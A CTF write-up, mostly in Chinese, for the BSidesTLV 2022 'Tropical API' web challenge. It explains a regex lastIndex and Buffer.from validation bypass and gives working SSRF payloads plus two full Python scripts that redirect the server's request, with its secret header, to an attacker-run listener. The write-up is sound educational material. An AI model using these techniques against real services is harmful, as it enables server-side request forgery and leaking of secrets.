# Tropical API Writeup

## 题目信息
- 比赛：BSidesTLV CTF 2022
- 类别：web
- 分值：Web, 23 Solves
- 协议：http
- 端口：1337
- 作者：BSidesTLV

## 题目概述

This internal API was accidentally exposed to the public. The server is an "SSRF-as-a-service" that pings FQDNs. It accepts hex-encoded FQDNs, validates them, and makes HTTP requests to `http://<fqdn>.ping-proxy/ping` with the flag in the `X-FLAG` header.

The goal: make the server send the HTTP request (with the flag) to a server we control, then capture the `X-FLAG` header.

## 源码分析

```javascript
import express from 'express';
import fetch from 'node-fetch';

if (!process.env.FLAG) {
    throw new Error('FLAG must be set');
}

const server = express();
server.use(express.static('public'));

server.post("/ping", express.json(), async function (req, res) {
    const errors = [];
    const noneHexRegex = /[^0-9a-f]/g;  // <-- BUG: 'g' flag makes test() stateful!
    const fqdns = Array.isArray(req.body.fqdn) ? req.body.fqdn : [req.body.fqdn];

    if (fqdns.length >= 5) {
        return res.status(400).json({ error: 'Too many FQDNs' });
    }

    for (let fqdn of fqdns) {
        if (typeof fqdn !== "string") {
            errors.push(`${fqdn} must be a string`);
            continue;
        }

        if (noneHexRegex.test(fqdn)) {  // <-- Stateful due to 'g' flag!
            errors.push(`${fqdn} should only contain hexadecimal characters`);
            continue;
        }

        let buf = Buffer.from(fqdn, "hex");  // <-- Stops at first non-hex char!

        if (buf.length !== 16) {
            errors.push(`${fqdn} must be 16 bytes long`);
            continue;
        }

        const url = `http://${fqdn}.ping-proxy/ping`;  // <-- Uses raw fqdn string!

        try {
            await fetch(url, {
                headers: {
                    'X-FLAG': process.env.FLAG  // <-- Flag is here!
                }
            });
        } catch (err) {
            errors.push(err.message);
        }
    }

    if (errors.length > 0) {
        res.status(500);
    }
    res.json({ errors });
});

server.listen(1337, function (err) {
    if (err) { throw err; }
    console.log('Server is up and running on http://localhost:1337');
});
```

### 关键观察

1. **`fqdn` 可以是数组**：`Array.isArray(req.body.fqdn) ? req.body.fqdn : [req.body.fqdn]` — 最多接受 4 个 FQDN。
2. **URL 使用原始字符串**：`http://${fqdn}.ping-proxy/ping` — URL 中的 `<fqdn>` 是原始十六进制字符串，**不是** `Buffer.from` 解码后的字节。
3. **Flag 在请求头中**：`X-FLAG: process.env.FLAG` — 如果能控制请求目标，就能捕获 flag。

## 漏洞分析

### 漏洞 1：JavaScript 正则表达式 `g` 标志 + `.test()` 的状态性

这是本题的核心漏洞。正则表达式 `noneHexRegex = /[^0-9a-f]/g` 带有 **`g`（global）标志**。

根据 [MDN 文档](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/RegExp/test)，当 `test()` 与带有 `g` 标志的正则一起使用时，`test()` 是**有状态的**：

- 每次调用 `.test()` 后，正则对象的 `lastIndex` 属性会被更新为匹配位置之后的位置。
- 下次调用 `.test()` 时，搜索会**从上次的 `lastIndex` 开始**，而不是从位置 0 开始。
- 如果 `lastIndex >= 字符串长度`，则搜索失败，返回 `false`，并将 `lastIndex` 重置为 0。

**这意味着：如果我们提交多个 FQDN，第一次 `.test()` 会设置 `lastIndex`，第二次 `.test()` 会从 `lastIndex` 开始搜索，从而可能跳过非十六进制字符。**

### 漏洞 2：`Buffer.from` 在遇到非十六进制字符时停止

`Buffer.from(fqdn, "hex")` 在遇到第一个非十六进制字符时会**停止解码**。因此，只要前 32 个字符是有效的十六进制字符，即使后面有非十六进制字符，也能产生 16 字节的 Buffer。

### 漏洞 3：URL 使用原始 `fqdn` 字符串

URL `http://${fqdn}.ping-proxy/ping` 直接使用原始 `fqdn` 字符串。如果我们能在 `fqdn` 中注入 URL 特殊字符（如 `@`、`#`、`/`、`:`），就能操纵 URL 结构。

## 解题思路

### 整体策略

1. **绕过正则检查**：利用 `g` 标志的 `lastIndex` 状态性
2. **通过 Buffer 长度检查**：确保前 32 个字符是十六进制
3. **构造可控 URL**：在 32 个十六进制字符之后注入 URL 特殊字符，使请求发到我们控制的服务器

### 方法一：相同 Payload 两次（数字 IP + `#` 片段）

**原理**：如果 payload 只在**最后一个位置**有一个非十六进制字符（如 `#`），那么：
- 第一次 `.test()`：在末尾找到 `#`，设置 `lastIndex = 字符串长度`
- 第二次 `.test()`：`lastIndex >= 字符串长度`，返回 `false`（绕过！）

**URL 片段技巧**：`#` 在 URL 中表示片段的开始。URL `http://<host>#.ping-proxy/ping` 中，`.ping-proxy/ping` 变成了片段，实际请求只发给 `<host>`。

**数字 IP 编码**：IP 地址可以用单个数字表示（十进制或八进制）。Node.js 的 WHATWG URL 解析器会自动将数字主机名转换为点分十进制 IP。八进制表示以 `0` 开头，所有数字 0-7 都是有效的十六进制字符。

**步骤**：

1. 获取本机 IP 地址（在 Docker 环境中是 agent 容器的 IP）
2. 将 IP 转换为十进制整数，再转换为八进制
3. 用前导 `0` 填充至 32 个字符
4. 末尾加 `#`
5. 发送 `{"fqdn": ["<payload>", "<payload>"]}`（同一个 payload 发两次）
6. 在本机启动 HTTP 服务器监听端口 80，捕获 `X-FLAG` 头

**示例**（假设 IP 为 `172.18.0.3`）：

```
IP: 172.18.0.3
十进制: 2886860803
八进制: 25404400003
填充至32字符: 00000000000000000000025404400003
加#: 00000000000000000000025404400003#
```

发送请求：
```json
{
    "fqdn": [
        "00000000000000000000025404400003#",
        "00000000000000000000025404400003#"
    ]
}
```

URL 解析结果：
- `http://00000000000000000000025404400003#.ping-proxy/ping`
- 主机: `172.18.0.3`（Node WHATWG URL 自动转换八进制数字为点分十进制）
- 路径: `/`（默认）
- 片段: `#.ping-proxy/ping`（被忽略）

### 方法二：`@agent:PORT#`（两个不同 Payload）

**原理**：`@` 在 URL 中分隔用户信息和主机。`http://<userinfo>@<host>:<port>#<fragment>` 将请求发到指定主机的指定端口，`.ping-proxy/ping` 变为片段。

由于 `@agent:8080#` 包含多个非十六进制字符（`@`、`g`、`n`、`t`、`:`、`#`），不能用相同 payload 两次的方法。需要用**两个不同 payload**：
- 第一个 payload 只用于设置 `lastIndex`（会被拒绝，但设置了 `lastIndex`）
- 第二个 payload 是实际攻击 payload（绕过正则检查）

**步骤**：

1. 第一个 payload：`N` 个十六进制字符 + `#`，其中 `N+1 >= 第二个 payload 的长度`
2. 第二个 payload：32 个十六进制字符 + `@agent:PORT#`
3. 第一个 `.test()` 设置 `lastIndex` 超过第二个 payload 的长度
4. 第二个 `.test()` 从 `lastIndex` 开始搜索，`lastIndex >= 字符串长度` → 返回 `false`（绕过！）

**示例**（端口 8080）：

```
Payload2: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa@agent:8080#  (44 chars)
Payload1: 0000000000000000000000000000000000000000000#  (44 chars, 43 hex + #)
```

发送请求：
```json
{
    "fqdn": [
        "0000000000000000000000000000000000000000000#",
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa@agent:8080#"
    ]
}
```

URL 解析结果：
- `http://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa@agent:8080#.ping-proxy/ping`
- 用户信息: `aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa`（被忽略）
- 主机: `agent`（Docker DNS 解析为 agent 容器 IP）
- 端口: `8080`
- 路径: `/`（默认）
- 片段: `#.ping-proxy/ping`（被忽略）

### 方法三：`@agent/`（两个不同 Payload，最简单）

与方法二类似，但用 `/` 代替 `#` 来终止主机名。`.ping-proxy/ping` 变成路径的一部分。

**示例**：

```
Payload2: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa@agent/  (39 chars)
Payload1: 00000000000000000000000000000000000000#  (39 chars, 38 hex + #)
```

发送请求：
```json
{
    "fqdn": [
        "00000000000000000000000000000000000000#",
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa@agent/"
    ]
}
```

URL 解析结果：
- `http://aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa@agent/.ping-proxy/ping`
- 主机: `agent`
- 端口: `80`（默认）
- 路径: `/.ping-proxy/ping`

## 完整解题脚本

以下脚本使用**方法二**（`@agent:PORT#`），适用于 Docker 环境。脚本会：
1. 在 agent 容器上启动 HTTP 服务器
2. 构造两个 payload
3. 发送请求到 target
4. 等待并捕获 `X-FLAG` 头

```python
import http.server
import threading
import json
import urllib.request

captured_flag = None

class FlagCaptureHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        global captured_flag
        # Capture X-FLAG header
        flag = self.headers.get('X-FLAG', '')
        if flag:
            captured_flag = flag
            print(f"[+] Captured flag: {flag}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, format, *args):
        pass  # Suppress default logging

# Step 1: Start HTTP server on port 8080
PORT = 8080
server = http.server.HTTPServer(("0.0.0.0", PORT), FlagCaptureHandler)
thread = threading.Thread(target=server.serve_forever, daemon=True)
thread.start()
print(f"[*] HTTP server listening on port {PORT}")

# Step 2: Craft payloads
# Payload 2: 32 hex chars + @agent:PORT#
#   - 32 hex chars satisfy Buffer.from (16 bytes)
#   - @agent:PORT redirects request to agent container via Docker DNS
#   - # turns .ping-proxy/ping into a URL fragment
payload2 = "a" * 32 + f"@agent:{PORT}#"
# Payload 1: must set lastIndex >= len(payload2)
#   - All hex chars + '#' at the end (lastIndex = length)
payload1 = "0" * (len(payload2) - 1) + "#"

print(f"[*] Payload 1: {payload1} (len={len(payload1)})")
print(f"[*] Payload 2: {payload2} (len={len(payload2)})")

# Step 3: Send request to target
target_url = "http://target:1337/ping"
data = json.dumps({"fqdn": [payload1, payload2]}).encode()
req = urllib.request.Request(
    target_url,
    data=data,
    headers={"Content-Type": "application/json"},
    method="POST"
)

print("[*] Sending request to target...")
try:
    resp = urllib.request.urlopen(req, timeout=10)
    print(f"[*] Response: {resp.read().decode()}")
except Exception as e:
    print(f"[*] Response error (expected): {e}")

# Step 4: Wait for flag
import time
for i in range(10):
    if captured_flag:
        break
    time.sleep(1)

if captured_flag:
    print(f"[+] FLAG: {captured_flag}")
else:
    print("[-] Flag not captured. Check network connectivity.")
```

### 备用脚本（方法一：数字 IP + `#`）

如果 `@agent` 方式不工作（例如 DNS 解析问题），可以使用数字 IP 方式：

```python
import http.server
import threading
import json
import urllib.request
import socket

captured_flag = None

class FlagCaptureHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        global captured_flag
        flag = self.headers.get('X-FLAG', '')
        if flag:
            captured_flag = flag
            print(f"[+] Captured flag: {flag}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")
    def log_message(self, format, *args):
        pass

# Step 1: Get own IP address
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.connect(("target", 1337))
my_ip = s.getsockname()[0]
s.close()
print(f"[*] My IP: {my_ip}")

# Step 2: Convert IP to octal numeric representation
parts = [int(p) for p in my_ip.split('.')]
decimal_ip = parts[0] * 16777216 + parts[1] * 65536 + parts[2] * 256 + parts[3]
octal_ip = oct(decimal_ip)[2:]  # Remove '0o' prefix
print(f"[*] Decimal: {decimal_ip}, Octal: {octal_ip}")

# Step 3: Pad with leading zeros to 32 chars, append '#'
padded = octal_ip.rjust(32, '0')
payload = padded + '#'
print(f"[*] Payload: {payload} (len={len(payload)})")

# Step 4: Start HTTP server on port 80
server = http.server.HTTPServer(("0.0.0.0", 80), FlagCaptureHandler)
thread = threading.Thread(target=server.serve_forever, daemon=True)
thread.start()
print("[*] HTTP server listening on port 80")

# Step 5: Send same payload twice
target_url = "http://target:1337/ping"
data = json.dumps({"fqdn": [payload, payload]}).encode()
req = urllib.request.Request(
    target_url, data=data,
    headers={"Content-Type": "application/json"}, method="POST"
)
print("[*] Sending request to target...")
try:
    resp = urllib.request.urlopen(req, timeout=10)
    print(f"[*] Response: {resp.read().decode()}")
except Exception as e:
    print(f"[*] Response error: {e}")

import time
for i in range(10):
    if captured_flag: break
    time.sleep(1)

if captured_flag:
    print(f"[+] FLAG: {captured_flag}")
else:
    print("[-] Flag not captured")
```

## 验证要点

以下是已验证的关键技术细节（在 Node.js 18 环境中测试通过）：

1. **正则 `g` 标志 + `.test()` 绕过**：同一 payload 发送两次，第一次设置 `lastIndex`，第二次返回 `false`
2. **`Buffer.from` 截断**：32 个十六进制字符 + 非十六进制字符 → 产生 16 字节 Buffer
3. **`#` URL 片段**：`http://<host>#.ping-proxy/ping` → 主机是 `<host>`，`.ping-proxy/ping` 是片段
4. **`@` URL 用户信息**：`http://<userinfo>@<host>:<port>#` → 请求发到 `<host>:<port>`
5. **八进制数字 IP**：Node.js WHATWG URL 解析器自动将八进制数字主机名转换为点分十进制 IP（如 `00000000000000000000025404400003` → `172.18.0.3`）
6. **Docker DNS**：在 Docker Compose 网络中，容器名（如 `agent`、`target`）可直接解析为容器 IP

## 解题流程总结

```
1. 启动 HTTP 服务器（监听 8080 端口）
       ↓
2. 构造两个 FQDN payload：
   - Payload 1: 43个'0' + '#'（设置 lastIndex=44）
   - Payload 2: 32个'a' + '@agent:8080#'（绕过正则，重定向到 agent）
       ↓
3. POST http://target:1337/ping
   Body: {"fqdn": ["000...000#", "aaa...aaa@agent:8080#"]}
       ↓
4. Target 服务器处理请求：
   - FQDN 1: 正则检查失败（含'#'），lastIndex 设为 44
   - FQDN 2: 正则检查绕过（lastIndex=44 >= len=44）
   - Buffer.from: 32 hex chars → 16 bytes ✓
   - URL: http://aaa...aaa@agent:8080#.ping-proxy/ping
   - fetch 发送请求到 agent:8080，带 X-FLAG 头
       ↓
5. Agent 的 HTTP 服务器收到请求，提取 X-FLAG 头中的 flag
       ↓
6. 提交 flag 到 flag_checker
```

## Flag

原始 CTF flag 格式为 `BSidesTLV2022{***REDACTED***}`。

在 Docker 环境中，flag 设置在 target 容器的环境变量 `FLAG` 中，通过 `X-FLAG` 请求头发送。使用上述方法捕获后提交到 `http://flag_checker:5000/check`。

## 参考

- [RegExp.prototype.test() - MDN](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/RegExp/test) — `g` 标志使 `test()` 有状态
- [Many Faces of IP Address](https://www.hacksparrow.com/networking/many-faces-of-ip-address.html) — IP 地址的多种表示方式
- [Original writeup by zeyu2001](https://ctf.zeyu2001.com/2022/bsidestlv-2022-ctf/tropical-api) — 原始解题报告